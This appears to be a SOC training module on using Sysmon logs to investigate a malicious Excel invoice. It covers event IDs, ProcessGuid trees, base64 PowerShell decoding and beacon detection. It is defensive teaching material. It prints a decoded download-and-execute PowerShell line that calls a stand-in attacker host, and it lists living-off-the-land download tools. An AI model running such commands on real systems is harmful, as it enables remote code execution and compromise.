---
id: m2-sysmon
lang: en
title: "Sysmon: seeing what processes do"
minutes: 180
outcomes:
  - "Explain what Sysmon adds beyond Security events and how its configuration decides what is logged."
  - "Read Sysmon events 1, 3, 11, 13 and 22 and follow parent-child process chains by ProcessGuid."
  - "Decode encoded PowerShell and read what it actually does."
  - "Spot malicious behaviour in process trees: Office spawning shells, downloaders, persistence, beaconing."
kit: "lil-soc@0.1.0"
signoff: {expert: pending, date: pending}
book: complete
---
## Ticket

**From:** Wanjiru Kamau
**Subject:** The invoice that ran PowerShell

An Accra finance laptop opened an "invoice" yesterday. The endpoint alerts are too noisy to trust, but Sysmon is installed on that laptop. Follow the process tree from the moment Excel opened the file: tell me exactly what ran, what it connected to, and whether it set itself up to survive a reboot.

## Before you begin

The lab gives you the laptop's Sysmon events as JSON and a tree viewer. You will decode base64 with Python's standard library — no tool to install, and **no malware**: every dataset is logs only.

```console
$ lil-check soc-tree SOC/S1/m2/accra-laptop-sysmon.jsonl --root EXCEL.EXE --head 1
1  2027-05-14T10:41:07Z  EXCEL.EXE -> cmd.exe  (ParentGuid {a1..})
$ python3 -c "import base64; print(base64.b64decode('SQBFAFgA').decode('utf-16-le'))"
IEX
```

The one idea to hold: **Security events tell you an account logged on; Sysmon tells you what it then *did*, process by process, and joins it all with a GUID that is never reused.** Windows reuses process IDs within minutes, so a PID chain lies; Sysmon's `ProcessGuid`/`ParentProcessGuid` link a parent to its children without ambiguity, so you can rebuild the exact tree — Excel → cmd → PowerShell → the thing it downloaded → the beacon. Reading that tree, and decoding the one encoded command in the middle of it, is the whole mission.

## Concept

**Sysmon** (System Monitor, from Microsoft Sysinternals) is a free Windows service that logs detailed activity to `Microsoft-Windows-Sysmon/Operational`. *What* it logs is controlled by an XML **configuration**; widely used community configurations (SwiftOnSecurity's, Olaf Hartong's `sysmon-modular`) are common starting points. Every exclusion in that config is a blind spot you choose on purpose.

### The events you will use most

| ID | Event | Why it matters |
|---|---|---|
| 1 | Process creation | Image, CommandLine, ParentImage, ParentCommandLine, User, hashes, ProcessGuid |
| 3 | Network connection | Image, DestinationIp, DestinationPort, DestinationHostname |
| 7 | Image (DLL) loaded | suspicious DLL loads (often filtered — noisy) |
| 8 | CreateRemoteThread | code injection into another process |
| 10 | ProcessAccess | access to `lsass.exe` memory (credential theft) |
| 11 | File created | TargetFilename (droppers, staging) |
| 12 / 13 | Registry key created / value set | persistence such as Run keys |
| 22 | DNS query | QueryName and the Image that asked |

A single event 1 carries the whole launch in its fields:

```json
{"TimeCreated":"2027-05-14T10:41:07Z","EventID":1,
 "Image":"C:\\Windows\\System32\\cmd.exe",
 "CommandLine":"cmd /c powershell -nop -w hidden -enc SQBFAFgAIAAoAE4A...",
 "ParentImage":"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
 "ParentCommandLine":"\"EXCEL.EXE\" \"C:\\Users\\ama\\Downloads\\invoice-4471.xlsm\"",
 "User":"KFL\\ama","ProcessGuid":"{a1b2c3d4-...}","ParentProcessGuid":"{9f8e7d6c-...}"}
```

`ParentImage` is Excel, `Image` is cmd, and the `CommandLine` already shows the encoded payload — one event, and you know a spreadsheet just launched a hidden PowerShell.

### The GUID is the thread that holds the tree together

`ProcessGuid` identifies one process for all time; `ParentProcessGuid` points at its creator. Join children to parents on these, never on PID — PIDs are recycled and will stitch together processes that have nothing to do with each other.

### Patterns that should stop you

| Pattern | Example | Meaning |
|---|---|---|
| Office spawning a shell | `EXCEL.EXE` → `powershell.exe`, `cmd.exe`, `wscript.exe`, `mshta.exe` | macro or exploit launching code |
| Encoded / hidden PowerShell | `powershell -nop -w hidden -enc <base64>` | deliberately obscured command |
| Living-off-the-land download | `certutil -urlcache -f http…`, `bitsadmin`, `mshta http…` | using trusted tools to fetch malware |
| Persistence | Run key value set (event 13), `schtasks /create`, a new service | survives reboot |
| Unexpected network | event 3 from a process that never normally connects | staging or command-and-control |
| Regular beacon | event 3 every ~60 s to one host | command-and-control check-in |

### Decode the encoded command

`-enc` (or `-EncodedCommand`) takes **UTF-16LE base64**. Decode it before you judge it:

```bash
python3 -c "import base64,sys; print(base64.b64decode(sys.argv[1]).decode('utf-16-le'))" 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...'
```

**Interactive:** The process tree. An invoice in Excel, four processes later the laptop is calling a stranger every minute. Expand each node to see the command line that launched it.

## Watch it done

Wanjiru follows the ProcessGuid chains on the laptop after 10:41:

1. **Event 1** — `EXCEL.EXE` → `cmd.exe /c powershell -nop -w hidden -enc SQBFAFgA...`.
2. She decodes the base64 (UTF-16LE) and reads what it really does:

```console
$ python3 -c "import base64,sys; print(base64.b64decode(sys.argv[1]).decode('utf-16-le'))" \
    'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...'
IEX (New-Object Net.WebClient).DownloadString('http://cdn-invoices.example/a.ps1')
```

`IEX` (Invoke-Expression) runs whatever it downloads — an in-memory downloader, nothing written to disk yet.
3. **Event 22** then **event 3** — powershell resolves `cdn-invoices.example`, then connects to `203.0.113.88:80`.
4. **Event 11** — `C:\Users\ama\AppData\Roaming\syncsvc.exe` created; **event 13** — a Run key value `SyncService` set to that path (persistence).
5. **Event 1** then **event 3 every ~60 s** — `syncsvc.exe` starts and beacons to `203.0.113.88:443`.

Her conclusion: "Macro-launched in-memory downloader, persistence by Run key, beaconing to 203.0.113.88. Isolate the laptop now; block the IP and the domain; hunt the `syncsvc.exe` hash across every KFL endpoint." Four of those five steps are invisible in the Windows Security log — Sysmon is why she can prove them.

## Lab

The kit provides `SOC/S1/m2/accra-laptop-sysmon.jsonl` (about 8,000 Sysmon events over one workday) and `lil-check soc-tree`, which prints a process tree from a ProcessGuid.

1. **Find Office children.** List every process whose parent is an Office application, with image, command line and time:

```sql
SELECT TimeCreated, Image, CommandLine, ParentImage
FROM read_json_auto('SOC/S1/m2/accra-laptop-sysmon.jsonl')
WHERE EventID = 1 AND ParentImage ILIKE '%\EXCEL.EXE' ESCAPE '\'
   OR ParentImage ILIKE '%\WINWORD.EXE' ESCAPE '\';
```

2. **Build the tree** from the first suspicious process using its ProcessGuid, and decode any encoded commands with the one-line Python decoder above.
3. **List the linked artefacts**: network destinations (event 3), DNS names (22), files created (11) and registry persistence (13) belonging to that tree.
4. **Write `SOC/S1/m2/findings.md`**: what happened; the evidence (event IDs, times, GUIDs); the indicators (file hash, domain, IP, path, registry value); and three recommended actions.
5. Run `lil-check soc-s1-m2`.

**Try it yourself:** take the decoded download URL and predict which two event IDs should appear next in the tree if the download succeeded (a name being resolved, then a connection). Find them and confirm the order — the DNS query (22) must precede the connection (3).

## Common mistakes

- Joining the tree on PID instead of ProcessGuid — PIDs are reused and you will graft unrelated processes together.
- Judging an `-enc` command without decoding it; the base64 is the whole point, and it is UTF-16LE, not UTF-8.
- Stopping at "PowerShell ran". *What* it ran — download, persistence, beacon — is the finding.
- Forgetting that the config decides what exists; if event 3 is excluded for PowerShell, the beacon simply will not be there to find (see Your variation).
- Reporting the beacon IP but not hunting the dropped file's hash across other endpoints — one laptop is rarely the whole story.

## Go deeper

Modern intrusions increasingly avoid writing a malware file at all — **fileless** techniques run everything in memory (`IEX ... DownloadString`), so event 1's command line and event 3's connection may be the only evidence. That is also why **event 10 (ProcessAccess to lsass.exe)** matters: stealing credentials from memory with a tool like Mimikatz shows up as a handle to `lsass.exe` with suspicious access rights, even when nothing is written to disk. And **PowerShell script-block logging (event 4104)** records the decoded script Windows actually compiled, which can catch what an attacker obfuscated to dodge the command line.

The beacon in step 5 is not just "some connections" — it is *regular* ones, and event 3 lets you measure that regularity directly (the same interval maths you will use on network data in Section S2):

```sql
WITH x AS (
  SELECT Image, DestinationIp, TimeCreated::TIMESTAMP AS t,
    epoch(TimeCreated::TIMESTAMP)
      - epoch(lag(TimeCreated::TIMESTAMP) OVER (PARTITION BY Image, DestinationIp ORDER BY TimeCreated)) AS gap
  FROM read_json_auto('SOC/S1/m2/accra-laptop-sysmon.jsonl') WHERE EventID = 3)
SELECT Image, DestinationIp, count(*) AS conns, median(gap) AS median_s,
       round(stddev_pop(gap) / avg(gap), 3) AS cv
FROM x WHERE gap IS NOT NULL GROUP BY Image, DestinationIp ORDER BY cv;
```

`syncsvc.exe` to `203.0.113.88` comes back with a median near 60 seconds and a coefficient of variation near zero — a metronome, not a human. Sysmon is free and widely deployed alongside commercial EDR precisely because its event IDs are the shared vocabulary of public detection rules — you will write detections against these exact fields in Module S3 with Sigma.

**Think it through:** the tree shows `EXCEL.EXE → powershell (encoded) → (nothing)`. No event 3, no event 11, no event 13 follow. Does that mean the attack failed? *(Not necessarily — check the Sysmon config. If event 3 is excluded for powershell.exe, a successful beacon would be invisible; the absence of evidence here may be a blind spot, not a clean result. Corroborate with firewall or proxy logs.)*

## Check yourself

1. Why link process events by ProcessGuid rather than PID?
2. A command contains `-enc` and a long base64 string. What encoding is inside, and how do you read it?
3. `EXCEL.EXE` is the parent of `cmd.exe`. Why is that worth investigating even before you read the command line?
4. Which event IDs show (a) a file being dropped, (b) persistence in the registry, (c) a beacon connection?
5. The tree ends at an encoded PowerShell command with no following events. Give the innocent explanation and the dangerous one.

**Answers.**
1. PIDs are reused within minutes, so a PID chain can join unrelated processes; ProcessGuid is unique for all time and links a process to its true parent and children.
2. UTF-16LE base64 — decode the base64, then decode the bytes as `utf-16-le` (`base64.b64decode(s).decode('utf-16-le')`).
3. Office applications do not normally launch command interpreters; `EXCEL.EXE → cmd.exe` is itself a strong signal of a malicious macro or document exploit, whatever the command turns out to be.
4. (a) event 11 (File created); (b) event 13 (registry value set); (c) event 3 (network connection), repeating on an interval for a beacon.
5. Innocent: the command did nothing networked and left no file (or the config filters those events). Dangerous: it ran a fileless, in-memory payload whose network activity is excluded by the Sysmon config — a blind spot, so corroborate elsewhere.

## Your variation

The Sysmon configuration on the Lagos laptops excludes event 3 for `powershell.exe` "to reduce noise". Write two sentences on the trade-off and what you would propose instead (for example, keep event 3 for powershell but exclude known-good destinations, so the beacon is still visible).

## Workplace note

Sysmon is everywhere as a free complement to EDR, and tuning its configuration is ongoing SOC work: every exclusion is a blind spot you chose deliberately, so it should be written down in your log-source map (Mission 7). Analysts who can read a Sysmon process tree and decode an obfuscated command are doing the core work of endpoint investigation — the same skill, at a bigger scale, behind every EDR product.

*Never run real malware samples on your own machine. All LIL datasets are logs only; no malicious files are provided.*
